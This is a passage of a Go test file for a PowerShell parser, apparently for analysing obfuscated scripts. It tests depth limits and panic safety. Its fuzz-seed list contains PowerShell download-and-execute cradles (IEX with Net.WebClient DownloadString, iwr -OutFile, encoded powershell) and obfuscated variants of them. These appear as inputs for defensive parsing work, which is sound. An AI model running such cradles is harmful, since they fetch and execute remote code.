		{"method call", nest("$a.M(", "1", ")")},
		{"static call", nest("[t]::M(", "1", ")")},
		{"string method call", nest("'x'.M(", "1", ")")},
		{"member name", nest("$a.(", "'b'", ")")},
		{"command arg", nest("& {", "1", "}")},
		{"string expansion", strNest},
	}
	for _, path := range paths {
		if d := dumpScript(Parse(path.src(300))); !strings.Contains(d, "Opaque") {
			t.Errorf("%s nested 300 deep: no Opaque past the depth cap", path.name)
		}
		if d := dumpScript(Parse(path.src(100))); strings.Contains(d, "Opaque") {
			t.Errorf("%s nested 100 deep: unexpected Opaque", path.name)
		}
	}
}

// parseSmallStack parses src with the goroutine stack limited to 8 MB, so
// recursion that the depth cap does not bound crashes the test instead of
// passing on the default 1 GB stack. (The result is checked outside: the
// test helpers recurse over trees that loops, not recursion, made deep.)
func parseSmallStack(src string) *Script {
	old := debug.SetMaxStack(8 << 20)
	defer debug.SetMaxStack(old)
	return Parse(src)
}

// robustInputs are every input from token_test.go plus unbalanced groups.
var robustInputs = []string{
	// TestTokenizeCoversInput
	"", " ",
	"IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')",
	`.("{1}{0}"-f 'EX','I') (&("{0}{1}" -f 'New-Obj','ect') ("{1}{0}"-f'lient','Net.WebC')).Invoke()`,
	"& ( $ENV:COMSPec[4,24,25]-jOin'') ('a'+'b') |% { $_.Value }",
	"'abc", "\"abc", "\"a $(\"b", "\"$(\"$(\"$(", "@'\nnever closed", "@\"\nnever closed",
	"${unterminated", "<# block never closed", "# line comment\n$x = 1", "$x = 1 `\n  + 2",
	"\xff\xfe$a\xc0", "'bad \xff inside'",
	"$", "@", "`", "-", ".", ":", "[", "]", ")", "}", "@x",
	"[a[[a[[a[[a", "((((((((((", ")))}}]]", "\x00\x01\x7f",
	"‘typographic’ + “quotes” – „more”", "$a.b`\n.c", "Write-Host a`nb `` c",
	"0x5A 1kb 1.5e3 1..5 42abc", "\r\n\r\n",
	// TestStrings
	`'it''s'`, "\"a`tb\"", `"say ""hi"""`, "\"`0`a`b`e`f`n`r`t`v`q`\"\"", "\"`u{263A}`u{1F600}\"",
	"\"`u{zz}\"", "'a`tb'", `"a $("b") c"`, `"a $(')') c"`, "@'\nline1\nline2\n'@",
	"@'  \r\nx''y\r\n'@", "@'\n'@", "@\"\nA`tB \"\"q\"\"\n\"@", "@\"\nabc`r\n\"@",
	"@\"\r\nabc\r\n\"@", "@\"\nabc`n\r\n\"@", "‘it’’s’", "“a””b”", "'mixed\"'",
	"\"abc`", "\"a $('b'",
	// TestExpandParts
	"\"a$x`$y$(1+1)b\"", `"$env:ComSpec"`, `"plain"`, `"${a b}x"`, `"a""b"`, `"a $ b $"`,
	`"$x:"`, `"$?"`, "@\"\nA$x B\n\"@", "@\"\n$x\n\"@", "@\"\nabc`r\r\n\"@", `""`,
	`'single $x'`, "@'\n$x\n'@", `"unterminated $x`,
	// TestVariables
	"$a", "${a b}", "${`c}", "${a`}b}", "$env:ComSpec", "${Env:ComSpec}", "$global:x",
	"$PsHomE", "$_", "$?", "$$", "$ENV:COMSPec[4,24,25]", "$x::Foo",
	// TestOperatorsAnyCase
	"'a' -REPLACE 'b'", "$x-creplace'b'", "('a')-iReplace$y", "'a' -bxor 'b'",
	"Invoke-WebRequest -Uri 'http://example.com/'", "iwr -Uri http://example.com/ -OutFile x.ps1 -UseB",
	"& $cmd -Uri x", "Write-Host (\"{0}\" -f 'a') -NoNewline", "powershell -NoP -Enc:abc",
	"Write-Host \"{0}\" -f 'a'", "-join ('a','b')", "Write-Host (\"{0}\" -f 'a')", "$x = -split 'a b'",
	// TestBackticksInWords
	"I`nv`oke-Ex`pression", "$wc.Down`l`oadString('x')", "IEX http://exa`mple.com/a.ps1",
	// TestNumbers
	"0x5A", "0X5a", "42", "1kb", "1.5", "1e3", "10l", "0x10L", "7MB", ".5", "1..5", "[char]39",
	// TestTypes
	"[char]", "[ChaR]", "[System.Text.Encoding]", "[char[]]", "[System.Collections.Generic.List[string]]",
	"$a[0]", "'abc'[0]", "(x)[0]", "$a.b[0]", "$a[0][1]", "[Convert]::FromBase64String($s)",
	"[int][char]'a'", "[4,26,25]",
	// TestObfuscatedLine, TestWordKeepsBracket, TestTrivia
	`.("{1}{0}"-f 'EX','I') (&("{0}{1}"-f 'New-Obj','ect') Net.WebClient).("{0}{1}" -f 'Download','String').Invoke($u)|&( $PsHomE[4]+$PshoME[34]+'X')`,
	"$a[$b | foo] -f 'x'", "$a[$b | foo 1] + 'x'", "foo a]b", "<# c #>$a # x\r\nfoo `\n -Bar",
	// FuzzTokenize seeds
	"\"a $(\"b $('c')\") `u{41}\"", "@'\nx\n'@", "@\"\n$x`r\n\"@", "[char[]]$a[0]", "\xff'",
	// Unbalanced groups
	"(", "{", "@(", "@{", "$(", "((", "{{", "@(@(", "(1", "{1", "@(1", "@{a=1", "$(1",
	"(}", "{)", "@(]", "(]", "[)", "$a[(1]", "($a.M(", "&(", ".(", "& {", "'a' -f (", "$x = (",
	"if (", "if ($a) {", "function f {", "try {} catch", "do {} while (", "foreach ($i in",
	"\"$(\"", "\"$(1\"", "$a.(", "$a::(", "[int](", "-join (", "$a | % {", "a,", "Write-Host a,",
}

func TestParseNeverPanics(t *testing.T) {
	for _, src := range robustInputs {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("Parse(%q) panicked: %v", src, r)
				}
			}()
			parse(t, src)
		}()
	}
}

func FuzzParse(f *testing.F) {
	addBenchSamples(f)
	for _, s := range robustInputs {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		parse(t, src)
	})
}
